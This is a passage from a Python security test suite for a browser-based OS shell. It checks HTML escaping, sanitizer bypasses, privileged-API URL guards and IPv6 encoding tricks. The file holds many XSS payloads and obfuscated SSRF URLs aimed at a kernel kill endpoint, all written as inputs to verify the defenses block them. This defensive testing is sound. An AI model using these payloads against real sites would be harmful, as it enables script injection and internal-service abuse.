        self.assertIs(res["acid2HasEyesObject"], True)
        self.assertIs(res["exfatToolsHasBody"], True)
        self.assertEqual(res["exfatToolsScriptsExecuted"], 0)
        self.assertEqual(res["unlistedLocalScriptsExecuted"], 0)
        self.assertNotIn("<script", str(res["unlistedLocalRendered"]).lower())
        self.assertGreaterEqual(int(str(res["jitSuiteScriptsExecuted"])), 1)
        self.assertGreaterEqual(int(str(res["jitSuiteCachedScriptsExecuted"])), 1)

    def test_04_h08_dom_xss_escaping_across_explorer_browser_toast_modal_and_guest(self) -> None:
        res = run_node_ts_harness(
            FULL_SHELL_TEST_MODULES,
            MOCK_BROWSER_DOM_JS
            + r"""
            const fn = new Function('toastContainer', jsCode + `\n
              const xssName = '<img src=x onerror="window.__exXss=1">.txt';
              const gridHtml = renderExfatGridHtml([{ name: xssName, type: 'file', size: 128, content: '' }]);
              const detailsHtml = renderExplorerDetailsTableHtml([
                { name: xssName, type: 'file', size: 128, content: '', dateModified: '<script>x</script>' },
              ]);
              const netErrHtml = renderNetworkErrorHtml(
                'http://evil.example/<img src=x onerror=alert(1)>',
                '<svg onload=alert(2)>'
              );
              renderDesktopToast('<img src=x onerror=alert(3)>', 'warning', '<b onmouseover=alert(4)>EvilApp</b>', 5000);
              const toastHtml = toastContainer.children[0] ? toastContainer.children[0].innerHTML : '';

              const modalRes = renderDesktopModal('<img src=x onerror=alert(5)>', 'Safe body');
              const modalHeader = modalRes.modalElement.children[0];
              const modalHeaderHtml = modalHeader ? modalHeader.innerHTML : '';

              const postedMessages = [], fakeContentWin = { postMessage: (msg) => postedMessages.push(msg) };
              const baseDeps = { iframe: { contentWindow: fakeContentWin }, activeWm: { getWindow: () => undefined, closeWindow: () => {} }, compiledWasmMod: { invokeHandler: () => 0 }, onShowToast: () => {}, getLiveSysStats: () => ({ memoryUsedMb: 10, memoryTotalMb: 64, osLabel: 'HR-OS', arch: 'x86_64' }) };
              createGuestRpcMessageHandler({ ...baseDeps, manifest: { id: 'app-denied', name: 'Denied', width: 400, height: 300 } })({ source: fakeContentWin, data: { appId: 'app-denied', type: HR_RPC_TYPES.APP_ACTION, action: 'blocked' } });
              if (postedMessages.length !== 0) throw new Error('Default-deny capability failed');
              const rpcHandler = createGuestRpcMessageHandler({ ...baseDeps, manifest: { id: 'app-demo', name: 'Demo', width: 400, height: 300, permissions: ['ipc'] } });
              rpcHandler({
                source: fakeContentWin,
                data: { appId: 'app-demo', type: HR_RPC_TYPES.APP_ACTION, action: '<img src=x onerror=alert(6)>' },
              });
              const guestSrcdoc = buildSandboxedGuestSrcdoc(
                { id: 'app-demo', name: '<img src=x onerror=alert(7)>', width: 400, height: 300 },
                { manifest: { id: 'app-demo', name: 'Demo', width: 400, height: 300 }, htmlTemplate: '<div id="hr-app-output"></div>', cssStyles: '', clientScript: 'throw new Error("boom");', wasmBase64: '', wasmBytes: 0 }
              );
              return {
                gridHtml, detailsHtml, netErrHtml, toastHtml, modalHeaderHtml,
                rpcPayload: postedMessages[0] ? String(postedMessages[0].payload || '') : '',
                guestSrcdoc,
              };
            `);
            for (const p of ['gridHtml', 'detailsHtml', 'netErrHtml', 'toastHtml']) void p;
            fs.writeSync(1, JSON.stringify(fn(toastContainer)) + '\n');
            process.exit(0);
            """,
        )
        for label in ("gridHtml", "detailsHtml", "netErrHtml", "toastHtml", "rpcPayload"):
            snippet = str(res[label])
            self.assertNotIn("<img src=x", snippet, f"Unescaped <img> XSS sink in {label}")
            self.assertNotIn("<svg onload=", snippet, f"Unescaped <svg> XSS sink in {label}")
            self.assertNotIn("<script>x", snippet, f"Unescaped <script> XSS sink in {label}")
            self.assertNotIn('onerror="window.__exXss=1"', snippet, f"Unescaped attribute breakout in {label}")

        self.assertIn("&lt;img src=x", str(res["gridHtml"]))
        self.assertIn("&lt;img src=x", str(res["detailsHtml"]))
        self.assertIn("&lt;img src=x", str(res["netErrHtml"]))
        self.assertIn("&lt;svg onload=alert(2)&gt;", str(res["netErrHtml"]))
        self.assertIn("&lt;img src=x", str(res["toastHtml"]))
        self.assertIn("&lt;b onmouseover=alert(4)&gt;", str(res["toastHtml"]))
        self.assertNotIn("<img src=x onerror=alert(5)>", str(res["modalHeaderHtml"]))
        self.assertIn("&lt;img src=x onerror=alert(6)&gt;", str(res["rpcPayload"]))

        guest_srcdoc = str(res["guestSrcdoc"])
        self.assertNotIn("<img src=x onerror=alert(7)>", guest_srcdoc)
        self.assertNotIn("errContainer.innerHTML =", guest_srcdoc)

    def test_05_r7_convergent_tag_stripping_and_fail_closed_html_sanitizer(self) -> None:
        res = run_node_ts_harness(
            [
                "boot/web_shell/core/types.ts",
                "boot/web_shell/ui/icons.ts",
                "boot/web_shell/core/vfs.ts",
                "boot/web_shell/core/exfat_service.ts",
                "boot/web_shell/apps/browser_offline_game.ts",
                "boot/web_shell/apps/browser_css_scope.ts",
                "boot/web_shell/apps/browser_sanitizer.ts",
                "boot/web_shell/apps/browser_chrome.ts",
            ],
            r"""
            const fn = new Function(jsCode + `\n
              const nestedScript8 =
                '<scr' + '<ba'.repeat(7) + '<base>' + 'se>'.repeat(7) +
                'ipt>evil()</scr' + '<ba'.repeat(7) + '<base>' + 'se>'.repeat(7) + 'ipt>';
              const nestedIframe8 =
                '<ifr' + '<ba'.repeat(7) + '<base>' + 'se>'.repeat(7) +
                'ame src="https://evil.example/frame.html">';
              const nestedEmbed8 =
                '<emb'.repeat(8) + '<embed src="x">' +
                'ed src="https://evil.example/flash.swf">'.repeat(8);
              const nonConvergent70 =
                '<scr' + '<ba'.repeat(70) + '<base>' + 'se>'.repeat(70) +
                'ipt>evil()</scr' + '<ba'.repeat(70) + '<base>' + 'se>'.repeat(70) + 'ipt>';
              const nonConvergentEmbed70 =
                '<emb'.repeat(70) + '<embed src="x">' +
                'ed src="https://evil.example/flash.swf">'.repeat(70);
              const unclosedScriptEof = '<p>Before</p><script src="https://evil.example/eof.js"';
              const wikiNestedLinkScript = '<scr<link rel="stylesheet" href="x">ipt>evil()</scr<link>ipt><p>WikiOk</p>';
              const benignMetaPage = '<meta charset="utf-8"><p>Clean paragraph</p>';
              return {
                outScript8: sanitizeUntrustedBrowserHtml(nestedScript8),
                outIframe8: sanitizeUntrustedBrowserHtml(nestedIframe8),
                outEmbed8: sanitizeUntrustedBrowserHtml(nestedEmbed8),
                outNonConv70: sanitizeUntrustedBrowserHtml(nonConvergent70),
                outNonConvEmbed70: sanitizeUntrustedBrowserHtml(nonConvergentEmbed70),
                outUnclosedScript: sanitizeUntrustedBrowserHtml(unclosedScriptEof),
                outWikiNestedLink: sanitizeUntrustedBrowserHtml(wikiNestedLinkScript, 'https://docs.example.org/page'),
                outBenignMeta: sanitizeUntrustedBrowserHtml(benignMetaPage),
              };
            `);
            fs.writeSync(1, JSON.stringify(fn()) + '\n');
            process.exit(0);
            """,
        )
        for key in (
            "outScript8",
            "outIframe8",
            "outEmbed8",
            "outNonConv70",
            "outNonConvEmbed70",
            "outUnclosedScript",
            "outWikiNestedLink",
        ):
            val = str(res[key]).lower()
            for tag in ("<script", "<iframe", "<embed", "<object", "<applet", "<base", "<meta", "<link"):
                self.assertNotIn(tag, val, f"Forbidden tag {tag} survived in {key}: {res[key]!r}")

        self.assertEqual(str(res["outScript8"]), "")
        self.assertEqual(str(res["outIframe8"]), "")
        self.assertEqual(str(res["outEmbed8"]), "")
        self.assertIn("&lt;", str(res["outNonConv70"]))
        self.assertIn("&lt;", str(res["outNonConvEmbed70"]))
        self.assertIn("&lt;script", str(res["outUnclosedScript"]).lower())
        self.assertEqual(str(res["outBenignMeta"]), "<p>Clean paragraph</p>")

    def test_06_r7_privileged_host_api_subresource_form_and_navigation_guards(self) -> None:
        res = run_node_ts_harness(
            FULL_SHELL_TEST_MODULES,
            MOCK_BROWSER_DOM_JS
            + r"""
            (async () => {
              const run = new Function('makeDomEl', jsCode + `\n
                return (async () => {
                  const fetchedUrls = [];
                  global.fetch = (u, opts) => {
                    fetchedUrls.push({ url: String(u), method: (opts && opts.method) || 'GET' });
                    return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve('<p>Unexpected</p>') });
                  };
                  global.window.fetch = global.fetch;

                  const attackHtml = [
                    '<img id="k1" src="http://10.0.2.2:18080/api/kernel/proc/kill?pid=501">',
                    '<img id="t1" src="/api/%74elemetry">',
                    '<a id="a1" href="http://127.0.0.1:18080/api/foo/../status">Status</a>',
                    '<img id="ss1" srcset="https://cdn.example.org/ok.png 1x, http://10.0.2.2:18080/api/kernel/proc/kill?pid=501 2x">',
                    '<img id="ss-ok" srcset="https://cdn.example.org/a.png 1x, https://cdn.example.org/b.png 2x">',
                    '<div id="st1" style="background:url(/api/kernel/status)">Styled</div>',
                    '<form id="f1" action="http://127.0.0.1:18080/api/apps/upload" method="POST">',
                    '<button type="submit" formaction="/api/kernel/proc/kill?pid=501">Send</button></form>',
                  ].join('');
                  const sanitizedAttack = sanitizeUntrustedBrowserHtml(attackHtml, 'https://evil.example/page.html');

                  let submitHandler = null;
                  const formSurface = { addEventListener: (ev, cb) => { if (ev === 'submit') submitHandler = cb; } };
                  const formGetNavs = [];
                  const formPostRenders = [];
                  bindBrowserFormSubmissions(
                    formSurface,
                    () => 'https://evil.example/index.html',
                    (u) => formGetNavs.push(u),
                    (u, html, title) => formPostRenders.push({ u, html, title })
                  );
                  const fireSubmit = (method, action, submitterFormAction = null) => submitHandler({
                    preventDefault: () => {},
                    submitter: submitterFormAction ? { getAttribute: (k) => k === 'formaction' ? submitterFormAction : null } : null,
                    target: {
                      getAttribute: () => null,
                      closest: (sel) => sel === 'form' ? {
                        getAttribute: (k) => k === 'method' ? method : (k === 'action' ? action : null),
                        querySelectorAll: () => [{ name: 'payload', value: '1', disabled: false }],
                      } : null,
                    },
                  });
                  fireSubmit('POST', 'http://127.0.0.1:18080/api/apps/upload');
                  fireSubmit('POST', 'https://example.org/ok', 'http://10.0.2.2:18080/api/kernel/proc/kill?pid=501');
                  fireSubmit('GET', '/api/foo/../telemetry');
                  await new Promise(r => setTimeout(r, 15));
                  const fetchesAfterForms = [...fetchedUrls];

                  const winEl = makeDomEl('win-browser'), winBody = makeDomEl('win-body');
                  const viewSurface = makeDomEl('browser-view-surface'), omnibox = makeDomEl('bnav-url', 'INPUT');
                  const statusText = makeDomEl('bnav-status-text');
                  omnibox.value = 'about:blank';
                  const tab1 = makeDomEl('tab-1');
                  tab1.classList.add('b-tab', 'active');
                  tab1.setAttribute('data-tab-id', 'tab-1');
                  tab1.setAttribute('data-url', 'about:blank');
                  const map = {
                    '.window-body': winBody, '#browser-view-surface': viewSurface,
                    '#bnav-url': omnibox, '#bnav-status-text': statusText,
                  };
                  winBody._map = map; winEl._map = map; winEl._mapAll = { '.b-tab': [tab1] };
                  bindBrowserControls(winEl);

                  fetchedUrls.length = 0;
                  const navTargets = [
                    'http://10.0.2.2:18080/api/kernel/status',
                    'http://127.0.0.1:18080/api/foo/../apps/upload',
                    'http://[::1]:18080/api/%74elemetry',
                    'http://10.0.2.2:18080/api/jsonp_fetch?url=http%3A%2F%2F127.0.0.1%3A18080%2Fapi%2Fstatus',
                    'http://10.0.2.2:18080/api/media_proxy?page=%2Fapi%2Fkernel%2Fstatus',
                  ];
                  const navSurfaces = [];
                  for (const target of navTargets) {
                    global.window.__hros_browser_navigate(target);
                    await new Promise(r => setTimeout(r, 10));
                    navSurfaces.push(viewSurface.innerHTML);
                  }
                  const fetchesAfterNav = [...fetchedUrls];

                  const hasHelper = typeof isPrivilegedHostApiUrl === 'function';
                  const helperChecks = hasHelper ? {
                    relBare: isPrivilegedHostApiUrl('/api/%6bernel/proc/kill'),
                    relBaseDir: isPrivilegedHostApiUrl('../status', 'http://10.0.2.2:18080/api/docs/index.html'),
                    schemeRel: isPrivilegedHostApiUrl('//127.0.0.1:18080/api/telemetry'),
                    localhostSub: isPrivilegedHostApiUrl('http://sub.localhost:18080/api/apps/list'),
                    zeroIp: isPrivilegedHostApiUrl('http://0.0.0.0:18080/api/status'),
                    guestSlirp: isPrivilegedHostApiUrl('http://10.0.2.15:18080/api/kernel/status'),
                    dnsSlirp: isPrivilegedHostApiUrl('http://10.0.2.3:18080/api/status'),
                    intIp: isPrivilegedHostApiUrl('http://2130706433:18080/api/kernel/status'),
                    hexIp: isPrivilegedHostApiUrl('http://0x7f000001:18080/api/status'),
                    octIp: isPrivilegedHostApiUrl('http://0177.0.0.1:18080/api/status'),
                    htmlEnt: isPrivilegedHostApiUrl('http&colon;&sol;&sol;127.0.0.1&#x3a;18080&sol;api&sol;%73tatus'),
                    jsonpUrl: isPrivilegedHostApiUrl('/api/jsonp_fetch?url=%2Fapi%2Ftelemetry'),
                    wikiPage: isPrivilegedHostApiUrl('/api/media_proxy?page=..%2F..%2Fapi%2Fkernel%2Fstatus'),
                    wikiImgOk: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=https%3A%2F%2Fcdn.example.org%2Fcommons%2Fa.png'),
                    echoOk: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/echo?msg=hi'),
                    toolsOk: isPrivilegedHostApiUrl('http://10.0.2.2:18080/tools.html'),
                  } : {};

                  return {
                    sanitizedAttack, fetchesAfterForms, formGetNavs, formPostRenders,
                    fetchesAfterNav, navSurfaces, hasHelper, helperChecks,
                  };
                })();
              `);
              fs.writeSync(1, JSON.stringify(await run(makeDomEl)) + '\n');
              process.exit(0);
            })().catch(err => { console.error(err); process.exit(1); });
            """,
        )
        sanitized = str(res["sanitizedAttack"]).lower()
        for leaked in (
            "/api/kernel",
            "/api/%74elemetry",
            "/api/telemetry",
            "/api/foo/../status",
            "/api/status",
            "/api/apps",
            "url(/api",
        ):
            self.assertNotIn(leaked, sanitized, f"Privileged URL leaked in sanitized HTML: {sanitized}")
        self.assertIn("https://cdn.example.org/a.png 1x", str(res["sanitizedAttack"]))

        self.assertEqual(res["fetchesAfterForms"], [])
        self.assertEqual(res["formGetNavs"], [])
        post_renders = res["formPostRenders"]
        assert isinstance(post_renders, list)
        self.assertEqual(len(post_renders), 3)
        for entry in post_renders:
            assert isinstance(entry, dict)
            self.assertIn("The page cannot be displayed", str(entry["html"]))

        self.assertEqual(res["fetchesAfterNav"], [])
        nav_surfaces = res["navSurfaces"]
        assert isinstance(nav_surfaces, list)
        self.assertEqual(len(nav_surfaces), 5)
        for surface_html in nav_surfaces:
            self.assertIn("The page cannot be displayed", str(surface_html))

        self.assertIs(res["hasHelper"], True)
        checks = res["helperChecks"]
        assert isinstance(checks, dict)
        for must_true in (
            "relBare",
            "relBaseDir",
            "schemeRel",
            "localhostSub",
            "zeroIp",
            "guestSlirp",
            "dnsSlirp",
            "intIp",
            "hexIp",
            "octIp",
            "htmlEnt",
            "jsonpUrl",
            "wikiPage",
        ):
            self.assertIs(checks[must_true], True, f"Expected isPrivilegedHostApiUrl true for {must_true}")
        for must_false in ("wikiImgOk", "echoOk", "toolsOk"):
            self.assertIs(checks[must_false], False, f"Expected isPrivilegedHostApiUrl false for {must_false}")

    def test_07_r7c_whatwg_tag_entities_css_comments_imageset_and_ipv6_bypasses(self) -> None:
        res = run_node_ts_harness(
            FULL_SHELL_TEST_MODULES,
            MOCK_BROWSER_DOM_JS
            + r"""
            const r7cPayloads = {
              malformedXAt: '<x@ onfocus=alert(1) autofocus tabindex=1>Hi</x@>',
              malformedBodyAt: '<body@ onclick=alert(1)>BodyText</body>',
              svgColonScript: '<svg:script>alert(1)</svg:script><p>AfterSvgScript</p>',
              unclosedStyle: '<p>SafeBefore</p><style>body { background: url("http://10.0.2.2:18080/api/kernel/proc/kill?pid=1"); }',
              endTagAttrStyle: '<style>@import "http://10.0.2.2:18080/api/kernel/status"; p { color: #111; }</style foo="bar"><p>AfterStyle</p>',
              leadingZeroKernel: '<img src="&#0000000104;ttp://10.0.2.2:18080/api/&#0000000107;ernel/proc/kill?pid=1">',
              leadingZeroJsDec: '<a href="&#0000000106;avascript:alert(1)">DecJs</a>',
              semicolonlessDecJs: '<a href="&#0000106avascript:alert(1)">NoSemiDec</a>',
              semicolonlessHexHttp: '<img src="&#x0000068ttp://10.0.2.2:18080/api/kernel/status">',
              semicolonlessHexTabJs: '<a href="&#x000006a\tavascript:alert(1)">NoSemiHexTab</a>',
              semicolonlessHexColonJs: '<a href="javascript&#x000003a//alert(1)">NoSemiColon</a>',
              cssCommentUrl: '<div style=\'background: url(/*)*/ "http://10.0.2.2:18080/api/kernel/proc/kill?pid=1")\'>Box</div>',
              cssImageSet: '<div style=\'background-image: image-set("http://10.0.2.2:18080/api/kernel/proc/kill?pid=1" 1x)\'>ImgSet</div>',
              cssWebkitImageSet: '<div style=\'background-image: -webkit-image-set("http://127.0.0.1:18080/api/telemetry" 1x, "https://cdn.example.org/ok.png" 2x)\'>WkImgSet</div>',
              cssCommentImportEsc: '<style>@/*c*/import "http://10.0.2.2:18080/api/status"; .x { background: u\\000072l(/*)*/ "http://10.0.2.2:18080/api/kernel/status"); } /* eof http://10.0.2.2:18080/api/kernel/status</style>',
              cssEscBalancedBypass: '<div style=\'--dummy: a\\62 url("https://cdn.example.org/ok.png"); background: \\75rl("http://10.0.2.2:18080/api/kernel/proc/kill?pid=1")\'>EscUrl</div>',
              svgStyleMxss: '<svg><style><img src=x onerror=alert(1)></style></svg>',
              svgSmilSetXss: '<svg><a href="https://example.org"><set attributeName="href" to="javascript:alert(1)"/><text>Smil</text></a></svg>',
              svgXlinkJs: '<svg><a id="svg-js" xlink:href="javascript:alert(1)"><text>SvgClick</text></a></svg>',
              svgXlinkApi: '<svg><a id="svg-api" xlink:href="http://10.0.2.2:18080/api/kernel/proc/kill?pid=1"><text>SvgApi</text></a></svg>',
            };
            (async () => {
              const run = new Function('makeDomEl', 'payloads', jsCode + `\n
                return (async () => {
                  const sanitizedMap = {};
                  for (const [k, v] of Object.entries(payloads)) {
                    sanitizedMap[k] = sanitizeUntrustedBrowserHtml(v, 'https://evil.example/post.html');
                  }

                  const fetchedUrls = [];
                  global.fetch = (u) => {
                    const s = String(u);
                    fetchedUrls.push(s);
                    if (s.includes('body_at.html')) {
                      return Promise.resolve({
                        ok: true, status: 200,
                        text: () => Promise.resolve('<body@ onclick=alert(1)>ScopedBodyCheck</body>'),
                      });
                    }
                    return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve('<p>OK</p>') });
                  };
                  global.window.fetch = global.fetch;

                  let surfaceClick = null;
                  const winEl = makeDomEl('win-browser'), winBody = makeDomEl('win-body');
                  const viewSurface = makeDomEl('browser-view-surface'), omnibox = makeDomEl('bnav-url', 'INPUT');
                  viewSurface.addEventListener = (ev, cb) => { if (ev === 'click') surfaceClick = cb; };
                  omnibox.value = 'about:blank';
                  const tab1 = makeDomEl('tab-1');
                  tab1.classList.add('b-tab', 'active');
                  tab1.setAttribute('data-tab-id', 'tab-1');
                  tab1.setAttribute('data-url', 'about:blank');
                  const map = { '.window-body': winBody, '#browser-view-surface': viewSurface, '#bnav-url': omnibox };
                  winBody._map = map; winEl._map = map; winEl._mapAll = { '.b-tab': [tab1] };
                  bindBrowserControls(winEl);

                  global.window.__hros_browser_navigate('https://evil.example/body_at.html');
                  await new Promise(r => setTimeout(r, 20));
                  const renderedBodyAtSurface = viewSurface.innerHTML;

                  fetchedUrls.length = 0;
                  let xlinkJsPrevented = false;
                  let xlinkNsPrevented = false;
                  if (surfaceClick) {
                    const fakeSvgAnchorJs = {
                      getAttribute: (k) => k === 'xlink:href' ? 'javascript:alert(1)' : null,
                      getAttributeNS: () => null,
                    };
                    surfaceClick({
                      preventDefault: () => { xlinkJsPrevented = true; },
                      target: { closest: (sel) => sel.startsWith('a') ? fakeSvgAnchorJs : null },
                    });
                    const fakeSvgAnchorNs = {
                      getAttribute: () => null,
                      getAttributeNS: (ns, local) => (ns === 'http://www.w3.org/1999/xlink' && local === 'href')
                        ? '&#0000000106;avascript:alert(1)' : null,
                    };
                    surfaceClick({
                      preventDefault: () => { xlinkNsPrevented = true; },
                      target: { closest: (sel) => sel.startsWith('a') ? fakeSvgAnchorNs : null },
                    });
                  }
                  await new Promise(r => setTimeout(r, 10));
                  const fetchesAfterXlinkClick = [...fetchedUrls];

                  const ipv6Checks = {
                    wikiZeroLoop1: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[0::1]%3A18080%2Ftools.html'),
                    wikiZeroLoop2: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[::0:1]%3A18080%2Ftools.html'),
                    wikiMappedDots: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[0::ffff:127.0.0.1]%3A18080%2Ftools.html'),
                    wikiMappedHex: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[0:0::ffff:7f00:0001]%3A18080%2Ftools.html'),
                    wikiMappedSlirp: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[::ffff:10.0.2.2]%3A18080%2Ftools.html'),
                    wikiCompatV4: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[::127.0.0.1]%3A18080%2Ftools.html'),
                    wikiUnspec: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[0::0]%3A18080%2Ftools.html'),
                    wikiLinkLocalFebf: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[febf::1]%3A18080%2Ftools.html'),
                    wikiUniqueLocal: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[fd00::1]%3A18080%2Ftools.html'),
                    wikiMalformedV6: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F[::1::1]%3A18080%2Ftools.html'),
                    directMappedApi: isPrivilegedHostApiUrl('http://[0::ffff:127.0.0.1]:18080/api/kernel/status'),
                    publicWikimediaV6Ok: isPrivilegedHostApiUrl('http://10.0.2.2:18080/api/media_proxy?url=https%3A%2F%2F[2620:0:861:ed1a::1]%2Fwiki%2FMain_Page'),
                  };

                  return {
                    sanitizedMap,
                    renderedBodyAtSurface,
                    xlinkJsPrevented,
                    xlinkNsPrevented,
                    fetchesAfterXlinkClick,
                    ipv6Checks,
                  };
                })();
              `);
              fs.writeSync(1, JSON.stringify(await run(makeDomEl, r7cPayloads)) + '\n');
              process.exit(0);
            })().catch(err => { console.error(err); process.exit(1); });
            """,
        )
        smap = res["sanitizedMap"]
        assert isinstance(smap, dict)
        for name, out_val in smap.items():
            low = str(out_val).lower()
            for bad in (
                "onfocus",
                "onclick",
                "<x@",
                "<body@",
                "<svg:script",
                "<set",
                "/api/kernel",
                "/api/telemetry",
                "/api/status",
                "@import",
                "javascript:",
                "</style foo",
                "&#0000000104;",
                "&#0000000106;",
                "&#0000106",
                "&#x0000068",
                "&#x000006a",
                "&#x000003a",
            ):
                self.assertNotIn(bad, low, f"Bypass payload {name} retained {bad!r}: {out_val!r}")

        self.assertIn("</style>", str(smap["unclosedStyle"]).lower())
        self.assertIn("</style>", str(smap["endTagAttrStyle"]).lower())
        self.assertIn("AfterStyle", str(smap["endTagAttrStyle"]))
        self.assertNotIn("<img", str(smap["svgStyleMxss"]).lower())

        body_surface = str(res["renderedBodyAtSurface"]).lower()
        self.assertNotIn("onclick", body_surface)
        self.assertNotIn("browser-page-body@", body_surface)

        self.assertIs(res["xlinkJsPrevented"], True)
        self.assertIs(res["xlinkNsPrevented"], True)
        self.assertEqual(res["fetchesAfterXlinkClick"], [])

        v6 = res["ipv6Checks"]
        assert isinstance(v6, dict)
        for must_block_key in (
            "wikiZeroLoop1",
            "wikiZeroLoop2",
            "wikiMappedDots",
            "wikiMappedHex",
            "wikiMappedSlirp",
            "wikiCompatV4",
            "wikiUnspec",
            "wikiLinkLocalFebf",
            "wikiUniqueLocal",
            "wikiMalformedV6",
            "directMappedApi",
        ):
            self.assertIs(v6[must_block_key], True, f"IPv6 bypass {must_block_key} was not blocked!")
        self.assertIs(v6["publicWikimediaV6Ok"], False)


if __name__ == "__main__":
    unittest.main()
